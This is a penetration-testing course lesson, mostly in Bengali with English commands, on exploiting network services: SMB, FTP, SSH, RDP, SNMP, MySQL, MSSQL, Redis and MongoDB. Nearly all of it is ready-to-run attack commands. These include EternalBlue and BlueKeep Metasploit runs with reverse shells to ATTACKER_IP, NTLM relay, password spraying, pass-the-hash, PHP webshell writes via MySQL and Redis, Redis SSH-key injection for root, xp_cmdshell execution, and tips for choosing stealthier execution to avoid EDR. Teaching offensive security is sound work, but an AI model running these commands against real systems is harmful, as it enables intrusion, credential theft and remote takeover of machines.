# ক্লাস ১৬: Network Exploitation — SMB, FTP, SSH, RDP, SNMP, Database Services 💥

> **লেভেল:** Intermediate | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Nmap (ক্লাস ০২), Metasploit (ক্লাস ০৪)

---

## 🎯 এই ক্লাসে যা শিখব

- SMB exploitation: EternalBlue, Relay, enumeration
- FTP: anonymous login, brute force, VSFTPD backdoor
- SSH: user enum, key cracking, tunneling/pivoting
- RDP: BlueKeep, Pass-the-Hash, brute force
- SNMP: community string attack, user enumeration
- Database services: MySQL, MSSQL, Redis, MongoDB

---

## 🗂️ SMB — Server Message Block

```bash
# Ports: 139/tcp (NetBIOS), 445/tcp (SMB direct)

# ══════════════════════════════════════
# SMB ENUMERATION
# ══════════════════════════════════════
smbclient -L //TARGET -N                    # null session share list
smbclient //TARGET/share -N                 # connect (no creds)
smbclient //TARGET/C$ -U administrator%Pass # with creds

# CrackMapExec:
cme smb TARGET                             # basic info
cme smb TARGET -u '' -p ''                 # null session
cme smb TARGET -u user -p pass --shares    # enumerate shares
cme smb TARGET -u user -p pass --users     # domain users
cme smb TARGET -u user -p pass --groups    # domain groups

# enum4linux (everything at once):
enum4linux -a TARGET
# Shows: users, shares, groups, password policy

# Nmap SMB scripts:
nmap --script smb-enum-shares,smb-enum-users TARGET
nmap --script smb-vuln-ms17-010 TARGET       # EternalBlue check

# ══════════════════════════════════════
# ETERNALBLUE (MS17-010) — WannaCry exploit
# ══════════════════════════════════════
# Affects: Windows Vista/7/8/Server 2008-2016 (unpatched)

# Check:
nmap --script smb-vuln-ms17-010 TARGET
# "State: VULNERABLE" → exploit করো!

# Metasploit:
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS TARGET
set LHOST ATTACKER_IP
set PAYLOAD windows/x64/meterpreter/reverse_tcp
exploit
# → NT AUTHORITY\SYSTEM shell!

# ══════════════════════════════════════
# SMB RELAY ATTACK
# ══════════════════════════════════════
# Prerequisite: SMB signing disabled

# Step 1: Check signing disabled:
nmap --script smb2-security-mode TARGET
# "Message signing enabled but not required" → vulnerable

# Or mass check:
cme smb NETWORK/24 --gen-relay-list relay_targets.txt

# Step 2: Disable SMB/HTTP in Responder:
nano /etc/responder/Responder.conf   # SMB=Off, HTTP=Off

# Step 3: Start Responder (capture NTLMv2):
sudo responder -I eth0 -rdwv

# Step 4: Relay with ntlmrelayx:
impacket-ntlmrelayx -tf relay_targets.txt -smb2support
# → Victim connects anywhere → relay → SAM dump!

# Interactive shell via relay:
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -i
# Listens on 127.0.0.1:XXXX → nc 127.0.0.1 XXXX → shell

# Execute command:
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami"

# ══════════════════════════════════════
# SMB BRUTE FORCE
# ══════════════════════════════════════
hydra -L users.txt -P passwords.txt smb://TARGET
cme smb TARGET -u users.txt -p passwords.txt --continue-on-success
# ⚠️ Spray 1 password to all users (avoid lockout!)
cme smb TARGET -u users.txt -p 'Winter2024!' --continue-on-success

# Lateral movement after creds:
impacket-psexec domain/user:pass@TARGET     # drops service
impacket-wmiexec domain/user:pass@TARGET    # WMI (stealthier)
impacket-smbexec domain/user:pass@TARGET    # temp service
```

---

## 📂 FTP — File Transfer Protocol

```bash
# Port: 21/tcp (control), 20/tcp (data)

# ══════════════════════════════════════
# ANONYMOUS LOGIN
# ══════════════════════════════════════
ftp TARGET
# Username: anonymous
# Password: (blank or anything)

ftp> ls -la
ftp> get secret.txt
ftp> put shell.php     # if writable + webroot → RCE!

# Nmap:
nmap --script ftp-anon,ftp-syslog TARGET -p 21

# ══════════════════════════════════════
# FTP BRUTE FORCE
# ══════════════════════════════════════
hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://TARGET
medusa -h TARGET -u admin -P rockyou.txt -M ftp

# ══════════════════════════════════════
# VSFTPD 2.3.4 BACKDOOR (CVE-2011-2523)
# ══════════════════════════════════════
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS TARGET
exploit
# → instant root shell from smiley face backdoor!

# ProFTPD mod_copy (unauthenticated file copy):
use exploit/unix/ftp/proftpd_modcopy_exec
```

---

## 🔑 SSH — Secure Shell

```bash
# Port: 22/tcp

# ══════════════════════════════════════
# USER ENUMERATION (OpenSSH < 7.7)
# ══════════════════════════════════════
# Timing-based: valid user responds faster
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS TARGET
set USER_FILE /usr/share/wordlists/metasploit/unix_users.txt
run

# ══════════════════════════════════════
# BRUTE FORCE
# ══════════════════════════════════════
hydra -L users.txt -P rockyou.txt ssh://TARGET -t 4

# ══════════════════════════════════════
# SSH KEY CRACKING
# ══════════════════════════════════════
# Find private key (id_rsa), crack passphrase:
ssh2john id_rsa > id_rsa.hash
john id_rsa.hash --wordlist=rockyou.txt
hashcat -a 0 -m 22921 id_rsa.hash rockyou.txt

# Login with cracked/found key:
chmod 600 id_rsa
ssh -i id_rsa user@TARGET

# ══════════════════════════════════════
# SSH TUNNELING / PIVOTING
# ══════════════════════════════════════
# Local forward: access internal:80 via localhost:8080
ssh -L 8080:INTERNAL_HOST:80 user@TARGET
# Browse: http://127.0.0.1:8080

# Dynamic SOCKS proxy (VPN-like):
ssh -D 1080 user@TARGET
# /etc/proxychains4.conf → socks5 127.0.0.1 1080
proxychains nmap INTERNAL_NETWORK

# Remote forward: expose attacker:8080 on TARGET:9090
ssh -R 9090:127.0.0.1:8080 user@TARGET
```

---

## 🖥️ RDP — Remote Desktop Protocol

```bash
# Port: 3389/tcp

# Check:
nmap -p 3389 --script rdp-enum-encryption TARGET

# ══════════════════════════════════════
# BRUTE FORCE
# ══════════════════════════════════════
hydra -L users.txt -P passwords.txt rdp://TARGET
crowbar -b rdp -s TARGET/32 -U users.txt -C pass.txt

# ══════════════════════════════════════
# BLUEKEEP (CVE-2019-0708)
# ══════════════════════════════════════
# Affects: Windows 7, Server 2003/2008
# Pre-auth wormable RCE!

# Check:
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS TARGET
run

# Exploit:
use exploit/windows/rdp/cve_2019_0708_bluekeep_rce
set RHOSTS TARGET
set target 1
set PAYLOAD windows/x64/meterpreter/reverse_tcp
exploit

# ══════════════════════════════════════
# PASS-THE-HASH ON RDP
# ══════════════════════════════════════
# Requires Restricted Admin mode (default in newer Windows):
xfreerdp /u:administrator /pth:NTLM_HASH /v:TARGET
# No password cracking needed!

# Connect with plaintext creds:
xfreerdp /u:user /p:password /v:TARGET:3389
```

---

## 📡 SNMP — Simple Network Management Protocol

```bash
# Port: 161/udp
# Community string = password (default: "public" / "private")

nmap -sU -p 161 TARGET

# ══════════════════════════════════════
# COMMUNITY STRING BRUTE FORCE
# ══════════════════════════════════════
echo -e "public\nprivate\nmanager\ncommunity" > communities.txt
onesixtyone -c communities.txt TARGET

# ══════════════════════════════════════
# ENUMERATION (snmpwalk)
# ══════════════════════════════════════
snmpwalk -v 2c -c public TARGET               # full MIB dump
snmpwalk -v 2c -c public TARGET 1.3.6.1       # from root OID

# Key OIDs:
# 1.3.6.1.2.1.1         → System info (OS, hostname, uptime)
# 1.3.6.1.2.1.25.4.2   → Running processes
# 1.3.6.1.2.1.6.13     → TCP connections
# 1.3.6.1.4.1.77.1.2.25 → Windows LOCAL USERS! (goldmine)
# 1.3.6.1.2.1.25.6.3   → Installed software list

# Get local Windows users:
snmpwalk -v 2c -c public TARGET 1.3.6.1.4.1.77.1.2.25

# snmp-check (formatted output):
snmp-check -v 2c -c public TARGET
# Shows: accounts, processes, network info, services

# Nmap:
nmap -sU -p 161 --script snmp-info,snmp-netstat,snmp-processes TARGET
```

---

## 🗄️ Database Service Exploitation

```bash
# ══════════════════════════════════════
# MYSQL (Port 3306)
# ══════════════════════════════════════
# Try no password:
mysql -h TARGET -u root
mysql -h TARGET -u root -p    # prompt for password

# Nmap scripts:
nmap --script mysql-info,mysql-empty-password,mysql-enum TARGET -p 3306

# After login:
SHOW DATABASES;
USE mysql;
SELECT user,password FROM user;        # dump hashes!
SELECT LOAD_FILE('/etc/passwd');        # file read (if FILE priv)

# Write webshell:
SELECT "<?php system($_GET['c']); ?>"
INTO OUTFILE '/var/www/html/shell.php';

# Brute force:
hydra -l root -P rockyou.txt mysql://TARGET

# ══════════════════════════════════════
# MSSQL / SQL Server (Port 1433)
# ══════════════════════════════════════
# Enumerate:
nmap --script ms-sql-info,ms-sql-config TARGET -p 1433

# Connect (impacket):
impacket-mssqlclient sa:password@TARGET
impacket-mssqlclient DOMAIN/user:pass@TARGET

# Enable xp_cmdshell → OS RCE:
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;          RECONFIGURE;
EXEC xp_cmdshell 'whoami';
# → OS commands as SQL Server service account!

# CrackMapExec:
cme mssql TARGET -u sa -p password -x "whoami"

# Metasploit:
use exploit/windows/mssql/mssql_payload

# ══════════════════════════════════════
# REDIS (Port 6379)
# ══════════════════════════════════════
# No auth by default!
redis-cli -h TARGET
> INFO server
> KEYS *
> GET <key>

# RCE via SSH key injection (if Redis runs as root!):
redis-cli -h TARGET config set dir /root/.ssh/
redis-cli -h TARGET config set dbfilename authorized_keys
echo -e "\n\nYOUR_PUB_KEY\n\n" | redis-cli -h TARGET -x set pwned
redis-cli -h TARGET bgsave
ssh root@TARGET -i your_priv_key    # passwordless root!

# RCE via webshell:
redis-cli -h TARGET config set dir /var/www/html
redis-cli -h TARGET config set dbfilename shell.php
redis-cli -h TARGET set pwned '<?php system($_GET["c"]); ?>'
redis-cli -h TARGET bgsave
# curl http://TARGET/shell.php?c=id

# ══════════════════════════════════════
# MONGODB (Port 27017)
# ══════════════════════════════════════
# No auth by default!
mongo --host TARGET
# or:
mongo TARGET:27017

show dbs
use mydb
show collections
db.users.find().pretty()       # dump users!
db.config.find()               # config/secrets
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Always try default credentials first!
# MySQL: root:(blank), root:root
# MSSQL: sa:(blank), sa:sa
# Redis: (no auth)
# MongoDB: (no auth)
# SNMP: public, private

# Tip 2: CME spray — avoid lockout
# Spray 1 password to ALL users → not 5 passwords to 1 user!
cme smb 10.10.10.0/24 -u users.txt -p 'Password123' --continue-on-success

# Tip 3: SNMP → Windows user goldmine
snmpwalk -v 2c -c public TARGET 1.3.6.1.4.1.77.1.2.25
# Returns all local Windows users without authentication!

# Tip 4: Redis → fastest root path
# Redis running as root + accessible?
# 3 commands → SSH key → root shell!

# Tip 5: MSSQL linked servers pivot
SELECT * FROM sys.servers;
EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SERVER_NAME]
# → RCE on LINKED server!

# Tip 6: SMB PsExec vs WMIexec vs SMBexec
# PsExec: drops a service binary (noisy, often caught)
# WMIexec: uses WMI (stealthier, no file drop)
# SMBexec: temp service (middle ground)
# Choose based on EDR/AV environment
```

---

## ✅ চেকলিস্ট

- [ ] enum4linux দিয়ে SMB enumerate করেছি
- [ ] EternalBlue Nmap দিয়ে detect ও Metasploit দিয়ে exploit করেছি
- [ ] SMB relay (Responder + ntlmrelayx) সেটআপ করেছি
- [ ] FTP anonymous login করে files দেখেছি
- [ ] SSH key crack করে login করেছি
- [ ] SSH dynamic tunnel (SOCKS proxy) দিয়ে pivot করেছি
- [ ] xfreerdp দিয়ে RDP connect করেছি
- [ ] SNMP community string brute করে Windows users পেয়েছি
- [ ] MySQL LOAD_FILE দিয়ে /etc/passwd পেয়েছি
- [ ] Redis SSH key injection দিয়ে root নিয়েছি (lab-এ)
- [ ] MongoDB db.users.find() দিয়ে credentials dump করেছি
